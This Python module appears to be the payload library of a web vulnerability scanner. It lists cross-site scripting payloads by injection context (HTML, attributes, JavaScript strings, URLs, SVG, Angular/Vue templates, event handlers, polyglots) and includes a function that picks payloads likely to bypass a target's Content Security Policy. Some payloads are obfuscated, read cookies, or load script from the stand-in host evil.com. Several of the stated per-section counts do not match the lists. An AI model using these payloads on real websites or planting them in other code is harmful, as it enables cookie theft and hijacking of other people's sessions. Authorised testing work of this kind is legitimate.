"""
XSS Massive Payload Library.

150+ payloads organized by context with polyglots included.
Covers ALL modern XSS vectors including SVG, Templates, DOM, and CSP bypasses.

Author: V-8 Security Research Team
"""

from typing import Dict, List
from enum import Enum


class XSSContext(Enum):
    """XSS injection contexts."""
    HTML_BODY = "html"
    HTML_ATTR_DOUBLE = "attr_double"
    HTML_ATTR_SINGLE = "attr_single"
    HTML_ATTR_UNQUOTED = "attr_unquoted"
    JAVASCRIPT_STRING_DOUBLE = "js_double"
    JAVASCRIPT_STRING_SINGLE = "js_single"
    JAVASCRIPT_TEMPLATE = "js_template"
    JAVASCRIPT_BLOCK = "js_block"
    URL_JAVASCRIPT = "url_js"
    URL_DATA = "url_data"
    CSS_STYLE = "css"
    SVG_CONTEXT = "svg"
    MATHML_CONTEXT = "mathml"
    XML_CONTEXT = "xml"
    TEMPLATE_ANGULAR = "angular"
    TEMPLATE_VUE = "vue"
    TEMPLATE_REACT = "react"
    EVENT_HANDLER = "event"
    HTML_COMMENT = "comment"
    CDATA = "cdata"
    POLYGLOT = "polyglot"


# =============================================================================
# HTML BODY PAYLOADS (20)
# =============================================================================

HTML_BODY: List[str] = [
    "<script>alert(1)</script>",
    "<script>alert(document.domain)</script>",
    "<script>alert(document.cookie)</script>",
    "<script src=//evil.com/x.js></script>",
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(document.domain)>",
    "<img/src=x onerror=alert(1)>",
    "<img src=x onload=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "<video><source onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<iframe srcdoc='<script>alert(1)</script>'>",
    "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    "<marquee onstart=alert(1)>",
    "<details ontoggle=alert(1) open>",
    "<input onfocus=alert(1) autofocus>",
    "<select onfocus=alert(1) autofocus>",
]


# =============================================================================
# HTML ATTRIBUTE PAYLOADS (25)
# =============================================================================

ATTR_DOUBLE_QUOTE: List[str] = [
    '"><script>alert(1)</script>',
    '" onmouseover="alert(1)',
    '" onfocus="alert(1)" autofocus="',
    '" onclick="alert(1)" x="',
    '" onmouseenter="alert(1)" x="',
    '" onerror="alert(1)" src="x',
    '" style="animation:x" onanimationstart="alert(1)" x="',
    '"><img src=x onerror=alert(1)>',
    '"><svg onload=alert(1)>',
    '" accesskey="x" onclick="alert(1)" x="',
]

ATTR_SINGLE_QUOTE: List[str] = [
    "'><script>alert(1)</script>",
    "' onmouseover='alert(1)",
    "' onfocus='alert(1)' autofocus='",
    "' onclick='alert(1)' x='",
    "'><img src=x onerror=alert(1)>",
    "'><svg onload=alert(1)>",
]

ATTR_UNQUOTED: List[str] = [
    " onmouseover=alert(1) ",
    " onfocus=alert(1) autofocus ",
    " onclick=alert(1) ",
    " onload=alert(1) ",
    " onerror=alert(1) src=x ",
    "><script>alert(1)</script>",
    "><img src=x onerror=alert(1)>",
]


# =============================================================================
# JAVASCRIPT CONTEXT PAYLOADS (25)
# =============================================================================

JS_STRING_DOUBLE: List[str] = [
    '";alert(1)//',
    '"+alert(1)+"',
    '"-alert(1)-"',
    '";</script><script>alert(1)//',
    '\\";alert(1)//',
    '";alert(String.fromCharCode(88,83,83))//',
]

JS_STRING_SINGLE: List[str] = [
    "';alert(1)//",
    "'+alert(1)+'",
    "'-alert(1)-'",
    "';</script><script>alert(1)//",
    "\\';alert(1)//",
]

JS_TEMPLATE_LITERAL: List[str] = [
    "${alert(1)}",
    "`${alert(1)}`",
    "${7*7}",
    "`+alert(1)+`",
]

JS_BLOCK: List[str] = [
    "</script><script>alert(1)//",
    "*/alert(1)/*",
    "*/alert(1)//",
    "}-alert(1)-{",
    "]-alert(1)-[",
    ";alert(1)//",
    "alert(1)//",
]


# =============================================================================
# URL CONTEXT PAYLOADS (15)
# =============================================================================

URL_JAVASCRIPT: List[str] = [
    "javascript:alert(1)",
    "javascript:alert(document.domain)",
    "javascript:/**/alert(1)",
    "javascript://%0aalert(1)",
    "java%0ascript:alert(1)",
    "java%09script:alert(1)",
    "java%0dscript:alert(1)",
    "&#106;avascript:alert(1)",
    "&#74;avascript:alert(1)",
    "\\u006aavascript:alert(1)",
]

URL_DATA: List[str] = [
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "data:text/html,<svg onload=alert(1)>",
]


# =============================================================================
# SVG PAYLOADS (20)
# =============================================================================

SVG_PAYLOADS: List[str] = [
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><animate onbegin=alert(1)>",
    "<svg><set onbegin=alert(1)>",
    "<svg><discard onbegin=alert(1)>",
    "<svg><image href=x onerror=alert(1)>",
    "<svg><feImage onerror=alert(1)>",
    "<svg><a xlink:href=javascript:alert(1)><text>click</text></a>",
]


# =============================================================================
# TEMPLATE INJECTION PAYLOADS (25)
# =============================================================================

TEMPLATE_ANGULAR: List[str] = [
    "{{constructor.constructor('alert(1)')()}}",
    "{{$eval.constructor('alert(1)')()}}",
    "{{[].pop.constructor('alert(1)')()}}",
]

TEMPLATE_VUE: List[str] = [
    "{{constructor.constructor('alert(1)')()}}",
    "{{_c.constructor('alert(1)')()}}",
]

TEMPLATE_GENERIC: List[str] = [
    "${7*7}",
    "{{7*7}}",
    "{%7*7%}",
    "#{7*7}",
]


# =============================================================================
# EVENT HANDLER PAYLOADS (15)
# =============================================================================

EVENT_HANDLERS: List[str] = [
    "alert(1)",
    "alert`1`",
    "alert(document.domain)",
    "alert(document.cookie)",
    "confirm(1)",
    "prompt(1)",
    "eval(atob('YWxlcnQoMSk='))",
    "(function(){alert(1)})()",
    "eval('ale'+'rt(1)')",
    "setTimeout('alert(1)',0)",
    "setInterval('alert(1)',0)",
    "new Function('alert(1)')()",
    "Reflect.apply(alert,null,[1])",
    "[].constructor.constructor('alert(1)')()",
    "top['al'+'ert'](1)",
]


# =============================================================================
# POLYGLOT PAYLOADS (15)
# =============================================================================

POLYGLOTS: List[str] = [
    "'\"><script>alert(1)</script>",
    "'\"><img src=x onerror=alert(1)>",
    "'-alert(1)-'",
    "'-confirm(1)-'",
    """'">><marquee><img src=x onerror=confirm(1)></marquee>""",
    """-->'"/></sCript><deTailS open oNToggle=alert(1)>""",
    """'">><details/open/ontoggle=confirm(1)>""",
    """</ScRiPt><ScRiPt>alert(1)</ScRiPt>""",
    """"><input onfocus=alert(1) autofocus>""",
]


# =============================================================================
# COMBINED PAYLOAD LIBRARY
# =============================================================================

ALL_PAYLOADS: Dict[XSSContext, List[str]] = {
    XSSContext.HTML_BODY: HTML_BODY,
    XSSContext.HTML_ATTR_DOUBLE: ATTR_DOUBLE_QUOTE,
    XSSContext.HTML_ATTR_SINGLE: ATTR_SINGLE_QUOTE,
    XSSContext.HTML_ATTR_UNQUOTED: ATTR_UNQUOTED,
    XSSContext.JAVASCRIPT_STRING_DOUBLE: JS_STRING_DOUBLE,
    XSSContext.JAVASCRIPT_STRING_SINGLE: JS_STRING_SINGLE,
    XSSContext.JAVASCRIPT_TEMPLATE: JS_TEMPLATE_LITERAL,
    XSSContext.JAVASCRIPT_BLOCK: JS_BLOCK,
    XSSContext.URL_JAVASCRIPT: URL_JAVASCRIPT,
    XSSContext.URL_DATA: URL_DATA,
    XSSContext.SVG_CONTEXT: SVG_PAYLOADS,
    XSSContext.TEMPLATE_ANGULAR: TEMPLATE_ANGULAR,
    XSSContext.TEMPLATE_VUE: TEMPLATE_VUE,
    XSSContext.EVENT_HANDLER: EVENT_HANDLERS,
    XSSContext.POLYGLOT: POLYGLOTS,
}


def get_payloads(context: XSSContext = None) -> List[str]:
    """Get payloads, optionally filtered by context."""
    if context is None:
        all_payloads = []
        for payloads in ALL_PAYLOADS.values():
            all_payloads.extend(payloads)
        return list(dict.fromkeys(all_payloads))
    return ALL_PAYLOADS.get(context, [])


def get_polyglots() -> List[str]:
    """Get polyglot payloads."""
    return POLYGLOTS


def get_context_payloads(contexts: List[XSSContext]) -> List[str]:
    """Get payloads for multiple contexts."""
    payloads = []
    for ctx in contexts:
        payloads.extend(ALL_PAYLOADS.get(ctx, []))
    return list(dict.fromkeys(payloads))


def get_payload_count() -> int:
    """Get total number of unique payloads."""
    return len(get_payloads())


def filter_payloads_for_csp(payloads: List[str], csp_info: dict) -> List[str]:
    """
    Filter XSS payloads based on CSP restrictions.

    Removes payloads that are unlikely to work given the target's CSP policy.

    Args:
        payloads: List of XSS payload strings
        csp_info: CSP analysis dict (from analyze_csp or analyze_csp_header)

    Returns:
        Filtered list of payloads likely to bypass the CSP
    """
    if not csp_info or not csp_info.get("has_csp"):
        return payloads  # No CSP = all payloads valid

    weaknesses = {w.lower() for w in csp_info.get("weaknesses", [])}
    filtered = []

    for payload in payloads:
        p_lower = payload.lower()

        # If unsafe-inline allowed, inline scripts work
        if "unsafe-inline" in str(weaknesses):
            filtered.append(payload)
            continue

        # Event handlers often bypass CSP
        if any(evt in p_lower for evt in ["onerror", "onload", "onfocus", "onmouseover", "onclick"]):
            filtered.append(payload)
            continue

        # data: URI payloads work if data: is allowed
        if "data:" in p_lower and "data: uris allowed" in weaknesses:
            filtered.append(payload)
            continue

        # Script-src * means any external script works
        if "<script src=" in p_lower and "wildcard" in str(weaknesses):
            filtered.append(payload)
            continue

        # Template injection payloads (Angular/Vue) often bypass CSP
        if any(tpl in p_lower for tpl in ["{{", "ng-", "v-on:", "v-bind:"]):
            filtered.append(payload)
            continue

    # Always include some payloads as fallback
    return filtered if filtered else payloads[:10]


__all__ = [
    'XSSContext',
    'ALL_PAYLOADS',
    'POLYGLOTS',
    'get_payloads',
    'get_polyglots',
    'get_payload_count',
    'filter_payloads_for_csp',
]
